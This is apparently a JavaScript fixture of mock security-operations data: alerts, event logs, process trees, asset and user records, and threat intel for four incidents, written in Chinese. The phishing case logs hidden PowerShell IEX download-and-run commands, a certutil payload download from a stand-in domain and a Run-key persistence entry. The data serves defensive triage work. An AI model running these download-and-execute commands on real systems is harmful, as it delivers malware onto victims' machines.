export const alerts = [
  {
    id: "ALT-2026-1042",
    title: "终端执行可疑 PowerShell 下载链",
    severity: "critical",
    status: "new",
    source: "EDR",
    kind: "endpoint",
    rule: "Suspicious PowerShell Download and Execution",
    createdAt: "2026-11-03T01:12:14Z",
    description:
      "财务终端 FIN-WS-023 上，WINWORD.EXE 启动 PowerShell，随后访问新注册域名并创建自启动项。",
    entity: {
      user: "lin.chen",
      host: "FIN-WS-023",
      ip: "10.20.14.23"
    },
    relatedAlertIds: ["ALT-2026-1038"],
    tags: ["执行", "PowerShell", "持久化"],
    businessContext: "财务共享终端，可访问年度预算与付款审批资料。"
  },
  {
    id: "ALT-2026-1039",
    title: "同一账号出现跨地区登录",
    severity: "medium",
    status: "new",
    source: "Identity / SIEM",
    kind: "identity",
    rule: "Impossible Travel",
    createdAt: "2026-11-03T00:57:00Z",
    description:
      "账号 zhao.min 在 38 分钟内先后从新加坡和中国大陆登录，触发不可能旅行模型。",
    entity: {
      user: "zhao.min",
      host: "SSO",
      ip: "198.51.100.44"
    },
    relatedAlertIds: [],
    tags: ["身份", "地理位置", "MFA"],
    businessContext: "研发部门普通账号，无生产环境特权。"
  },
  {
    id: "ALT-2026-1031",
    title: "管理员账号连续失败后成功登录",
    severity: "high",
    status: "new",
    source: "Identity / SIEM",
    kind: "identity",
    rule: "Password Spray Followed by Successful Authentication",
    createdAt: "2026-11-02T18:47:00Z",
    description:
      "admin.svc 遭到来路不明的连续认证失败，随后使用兼容旧协议完成一次成功登录。",
    entity: {
      user: "admin.svc",
      host: "AD-DC-01",
      ip: "198.51.100.77"
    },
    relatedAlertIds: ["ALT-2026-1029"],
    tags: ["凭据", "管理员", "旧协议"],
    businessContext: "域管理服务账号，可管理身份目录与大批终端。"
  },
  {
    id: "ALT-2026-1026",
    title: "终端向云盘传输 1.8 GB 数据",
    severity: "medium",
    status: "new",
    source: "DLP / Proxy",
    kind: "data",
    rule: "Unusual Outbound Data Volume",
    createdAt: "2026-11-02T14:33:00Z",
    description:
      "研发终端向外部云盘域名上传 1.8 GB 数据，超过该账号过去 30 天基线。",
    entity: {
      user: "wang.lei",
      host: "RD-WS-114",
      ip: "10.31.8.66"
    },
    relatedAlertIds: [],
    tags: ["数据外传", "DLP", "云存储"],
    businessContext: "研发测试终端，仅保存公开文档与测试样本。"
  }
];

export const events = [
  {
    id: "EV-1042-01",
    alertId: "ALT-2026-1042",
    timestamp: "2026-11-03T00:54:18Z",
    source: "Identity",
    host: "FIN-WS-023",
    user: "lin.chen",
    ip: "10.20.14.23",
    action: "authentication",
    severity: "info",
    message: "受管终端通过 MFA 完成交互式登录",
    details: { mfa: true, managedDevice: true, signals: ["mfa_success"] },
    raw: "event=login user=lin.chen host=FIN-WS-023 mfa=ok device=managed"
  },
  {
    id: "EV-1042-02",
    alertId: "ALT-2026-1042",
    timestamp: "2026-11-03T01:11:52Z",
    source: "Mail Gateway",
    host: "MAIL-GW-02",
    user: "lin.chen",
    ip: "203.0.113.19",
    action: "email_delivered",
    severity: "info",
    message: "收到自称供应商的发票邮件，附件为启用宏的 DOCM",
    details: {
      subject: "10月发票补充材料",
      attachment: "invoice_oct_final.docm",
      sender: "billing@vendor-payment.example"
    },
    raw: "action=deliver attachment=invoice_oct_final.docm macro=present sender=billing@vendor-payment.example"
  },
  {
    id: "EV-1042-03",
    alertId: "ALT-2026-1042",
    timestamp: "2026-11-03T01:12:08Z",
    source: "EDR",
    host: "FIN-WS-023",
    user: "lin.chen",
    ip: "10.20.14.23",
    action: "process_start",
    severity: "high",
    message: "WINWORD.EXE 启动 PowerShell，命令行包含隐藏窗口与远程下载参数",
    details: {
      pid: 4812,
      ppid: 3920,
      parent: "WINWORD.EXE",
      child: "powershell.exe",
      suspiciousProcessChain: true,
      signals: ["suspicious_process_chain"]
    },
    raw: "WINWORD.EXE -> powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString(...)"
  },
  {
    id: "EV-1042-04",
    alertId: "ALT-2026-1042",
    timestamp: "2026-11-03T01:12:10Z",
    source: "DNS",
    host: "FIN-WS-023",
    user: "lin.chen",
    ip: "10.20.14.23",
    action: "dns_query",
    severity: "high",
    message: "终端首次查询新注册域名 cdn-metrics.example",
    details: {
      domain: "cdn-metrics.example",
      domainAgeDays: 4,
      firstSeen: true
    },
    raw: "query=cdn-metrics.example type=A answer=192.0.2.42"
  },
  {
    id: "EV-1042-05",
    alertId: "ALT-2026-1042",
    timestamp: "2026-11-03T01:12:13Z",
    source: "Firewall",
    host: "FIN-WS-023",
    user: "lin.chen",
    ip: "10.20.14.23",
    action: "network_connect",
    severity: "critical",
    message: "powershell.exe 连接外部地址 192.0.2.42:443",
    details: {
      destinationIp: "192.0.2.42",
      destinationPort: 443,
      process: "powershell.exe",
      bytesOut: 7842,
      bytesIn: 124880
    },
    raw: "dst=192.0.2.42:443 process=powershell.exe out=7842 in=124880"
  },
  {
    id: "EV-1042-06",
    alertId: "ALT-2026-1042",
    timestamp: "2026-11-03T01:12:18Z",
    source: "EDR",
    host: "FIN-WS-023",
    user: "lin.chen",
    ip: "10.20.14.23",
    action: "file_create",
    severity: "high",
    message: "PowerShell 在用户临时目录写入 upd-cache.ps1",
    details: {
      path: "C:\\Users\\lin.chen\\AppData\\Local\\Temp\\upd-cache.ps1",
      sha256: "be20a45ef985a4d2d8c387bb62df0c2e9f8c1952a37fbb27a09e726341d26d7d",
      suspiciousProcessChain: true
    },
    raw: "process=powershell.exe file=C:\\Users\\lin.chen\\AppData\\Local\\Temp\\upd-cache.ps1"
  },
  {
    id: "EV-1042-07",
    alertId: "ALT-2026-1042",
    timestamp: "2026-11-03T01:12:24Z",
    source: "EDR",
    host: "FIN-WS-023",
    user: "lin.chen",
    ip: "10.20.14.23",
    action: "registry_change",
    severity: "critical",
    message: "创建 HKCU Run 自启动项，指向已下载的 PowerShell 脚本",
    details: {
      key: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OfficeCache",
      persistence: true,
      signals: ["persistence"]
    },
    raw: "registry=HKCU\\...\\Run value=OfficeCache data=powershell -f upd-cache.ps1"
  },
  {
    id: "EV-1042-08",
    alertId: "ALT-2026-1042",
    timestamp: "2026-11-03T01:12:31Z",
    source: "EDR",
    host: "FIN-WS-023",
    user: "lin.chen",
    ip: "10.20.14.23",
    action: "process_start",
    severity: "high",
    message: "certutil.exe 被用于二次下载与文件解码",
    details: {
      parent: "powershell.exe",
      child: "certutil.exe",
      suspiciousProcessChain: true
    },
    raw: "powershell.exe -> certutil.exe -urlcache -split -f https://cdn-metrics.example/p.b64 %TEMP%\\p.bin"
  },
  {
    id: "EV-1039-01",
    alertId: "ALT-2026-1039",
    timestamp: "2026-11-03T00:14:04Z",
    source: "Identity",
    host: "SSO",
    user: "zhao.min",
    ip: "198.51.100.44",
    action: "authentication",
    severity: "info",
    message: "通过公司新加坡 VPN 出口完成 MFA 登录",
    details: {
      geo: "Singapore",
      vpn: "vpn-ap-sg.corp.example",
      mfa: true,
      managedDevice: true,
      deviceId: "DEV-7E83",
      signals: ["mfa_success", "corporate_vpn"]
    },
    raw: "user=zhao.min vpn=vpn-ap-sg.corp.example geo=SG mfa=ok device=DEV-7E83"
  },
  {
    id: "EV-1039-02",
    alertId: "ALT-2026-1039",
    timestamp: "2026-11-03T00:52:37Z",
    source: "Identity",
    host: "SSO",
    user: "zhao.min",
    ip: "198.51.100.44",
    action: "authentication",
    severity: "medium",
    message: "通过公司上海 VPN 出口重新连接，设备指纹未变化",
    details: {
      geo: "China",
      vpn: "vpn-cn-sh.corp.example",
      mfa: true,
      managedDevice: true,
      deviceId: "DEV-7E83",
      signals: ["mfa_success", "corporate_vpn"]
    },
    raw: "user=zhao.min vpn=vpn-cn-sh.corp.example geo=CN mfa=ok device=DEV-7E83"
  },
  {
    id: "EV-1039-03",
    alertId: "ALT-2026-1039",
    timestamp: "2026-11-03T00:55:22Z",
    source: "SaaS Audit",
    host: "SSO",
    user: "zhao.min",
    ip: "198.51.100.44",
    action: "resource_access",
    severity: "info",
    message: "仅访问日常代码仓库与项目文档，无敏感数据下载",
    details: { resources: ["git", "wiki"], sensitiveResourceAccess: false },
    raw: "resources=git,wiki sensitive_access=false"
  },
  {
    id: "EV-1031-01",
    alertId: "ALT-2026-1031",
    timestamp: "2026-11-02T18:09:11Z",
    source: "Identity",
    host: "AD-DC-01",
    user: "admin.svc",
    ip: "198.51.100.77",
    action: "authentication_failed",
    severity: "medium",
    message: "来自同一来源的连续管理员账号认证失败",
    details: {
      failedAttempts: 18,
      windowMinutes: 38,
      protocol: "Kerberos",
      signals: ["many_failures"]
    },
    raw: "user=admin.svc src=198.51.100.77 failures=18 protocol=kerberos"
  },
  {
    id: "EV-1031-02",
    alertId: "ALT-2026-1031",
    timestamp: "2026-11-02T18:46:58Z",
    source: "Identity",
    host: "AD-DC-01",
    user: "admin.svc",
    ip: "198.51.100.77",
    action: "authentication_succeeded",
    severity: "critical",
    message: "管理员账号登录成功，认证协议为旧版 NTLM",
    details: {
      protocol: "NTLM",
      legacyAuth: true,
      baselineProtocol: "Kerberos",
      mfa: false,
      signals: ["successful_legacy_auth"]
    },
    raw: "user=admin.svc auth=success protocol=ntlm mfa=false"
  },
  {
    id: "EV-1031-03",
    alertId: "ALT-2026-1031",
    timestamp: "2026-11-02T18:48:02Z",
    source: "Directory Audit",
    host: "AD-DC-01",
    user: "admin.svc",
    ip: "198.51.100.77",
    action: "directory_query",
    severity: "high",
    message: "账号查询多个高权限组成员，但尚无修改操作",
    details: { targetGroups: ["Domain Admins", "Tier0-Ops"], changesMade: false },
    raw: "action=group_enumeration groups=Domain Admins,Tier0-Ops changes=false"
  },
  {
    id: "EV-1026-01",
    alertId: "ALT-2026-1026",
    timestamp: "2026-11-02T14:08:41Z",
    source: "Proxy / DLP",
    host: "RD-WS-114",
    user: "wang.lei",
    ip: "10.31.8.66",
    action: "egress_transfer",
    severity: "medium",
    message: "签名的公司备份代理向批准云盘上传 1.8 GB 测试构建产物",
    details: {
      process: "backup-agent.exe",
      signed: true,
      destination: "corp-backup.example-drive.example",
      bytes: 1932735283,
      approvedAutomation: true,
      trustedDestination: true,
      signals: ["signed_process", "approved_automation", "trusted_destination"]
    },
    raw: "process=backup-agent.exe signed=true dst=corp-backup.example-drive.example bytes=1932735283 policy=approved"
  },
  {
    id: "EV-1026-02",
    alertId: "ALT-2026-1026",
    timestamp: "2026-11-02T14:10:04Z",
    source: "DLP",
    host: "RD-WS-114",
    user: "wang.lei",
    ip: "10.31.8.66",
    action: "content_scan",
    severity: "info",
    message: "DLP 扫描未发现客户数据、密钥或受限项目文件",
    details: { classification: "public-test-build", sensitiveContent: false },
    raw: "classification=public-test-build sensitive=false"
  }
];

export const processTrees = {
  "FIN-WS-023": [
    {
      pid: 3920,
      ppid: 1112,
      name: "WINWORD.EXE",
      user: "lin.chen",
      signed: true,
      commandLine: "\"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE\""
    },
    {
      pid: 4812,
      ppid: 3920,
      name: "powershell.exe",
      user: "lin.chen",
      signed: true,
      commandLine:
        "powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('https://cdn-metrics.example/a')"
    },
    {
      pid: 4877,
      ppid: 4812,
      name: "certutil.exe",
      user: "lin.chen",
      signed: true,
      commandLine: "certutil.exe -urlcache -split -f https://cdn-metrics.example/p.b64 p.bin"
    }
  ],
  "RD-WS-114": [
    {
      pid: 2804,
      ppid: 1108,
      name: "backup-agent.exe",
      user: "wang.lei",
      signed: true,
      commandLine: "backup-agent.exe --job nightly-test-artifacts --target corp-backup"
    }
  ]
};

export const assets = {
  "FIN-WS-023": {
    hostname: "FIN-WS-023",
    owner: "Finance / 林晨",
    criticality: "high",
    os: "Windows 11 Enterprise 24H2",
    edrOnline: true,
    isolationSupported: true,
    sensitiveData: ["FY26 预算", "供应商付款审批"],
    signals: ["sensitive_asset"]
  },
  "RD-WS-114": {
    hostname: "RD-WS-114",
    owner: "R&D / 王磊",
    criticality: "medium",
    os: "Windows 11 Enterprise 24H2",
    edrOnline: true,
    isolationSupported: true,
    sensitiveData: ["公开测试样本"],
    signals: []
  },
  "AD-DC-01": {
    hostname: "AD-DC-01",
    owner: "IT Infrastructure",
    criticality: "critical",
    os: "Windows Server 2022",
    edrOnline: true,
    isolationSupported: false,
    sensitiveData: ["身份目录", "域管理配置"],
    signals: ["sensitive_asset"]
  }
};

export const users = {
  "lin.chen": {
    displayName: "林晨",
    department: "Finance",
    privileged: false,
    mfaEnabled: true,
    lastPasswordChangeDays: 31,
    riskLevel: "normal"
  },
  "zhao.min": {
    displayName: "赵敏",
    department: "R&D",
    privileged: false,
    mfaEnabled: true,
    lastPasswordChangeDays: 63,
    riskLevel: "normal"
  },
  "admin.svc": {
    displayName: "域管理服务账号",
    department: "IT Infrastructure",
    privileged: true,
    mfaEnabled: false,
    lastPasswordChangeDays: 186,
    riskLevel: "sensitive"
  },
  "wang.lei": {
    displayName: "王磊",
    department: "R&D",
    privileged: false,
    mfaEnabled: true,
    lastPasswordChangeDays: 44,
    riskLevel: "normal"
  }
};

export const threatIntel = {
  "192.0.2.42": {
    type: "ip",
    reputation: "malicious",
    confidence: 98,
    labels: ["C2", "PowerShell stager"],
    source: "内部沙箱 + 商业威胁情报",
    lastSeen: "2026-11-02T22:41:00Z",
    summary: "过去 7 天关联 26 个恶意 PowerShell 下载事件。"
  },
  "cdn-metrics.example": {
    type: "domain",
    reputation: "malicious",
    confidence: 96,
    labels: ["Phishing", "Malware delivery"],
    source: "DNS 信誉库",
    lastSeen: "2026-11-03T00:21:00Z",
    summary: "4 天前注册，托管多个仿冒供应商下载页。"
  },
  "198.51.100.77": {
    type: "ip",
    reputation: "malicious",
    confidence: 93,
    labels: ["Anonymizer", "Password spray"],
    source: "内部行为情报",
    lastSeen: "2026-11-02T19:03:00Z",
    summary: "过去 24 小时对多个租户发起管理员账号喷洒。"
  },
  "198.51.100.44": {
    type: "ip",
    reputation: "trusted",
    confidence: 99,
    labels: ["Corporate VPN"],
    source: "资产与网络清单",
    lastSeen: "2026-11-03T00:57:00Z",
    summary: "公司新加坡 VPN 公共出口，受企业策略管控。"
  },
  "corp-backup.example-drive.example": {
    type: "domain",
    reputation: "trusted",
    confidence: 99,
    labels: ["Approved backup"],
    source: "企业应用白名单",
    lastSeen: "2026-11-02T14:10:00Z",
    summary: "研发测试产物备份的批准目标。"
  }
};

export function findAlert(alertId) {
  return alerts.find((alert) => alert.id === alertId) ?? null;
}

export function getEventsForAlert(alertId) {
  return events
    .filter((event) => event.alertId === alertId)
    .sort((a, b) => a.timestamp.localeCompare(b.timestamp));
}
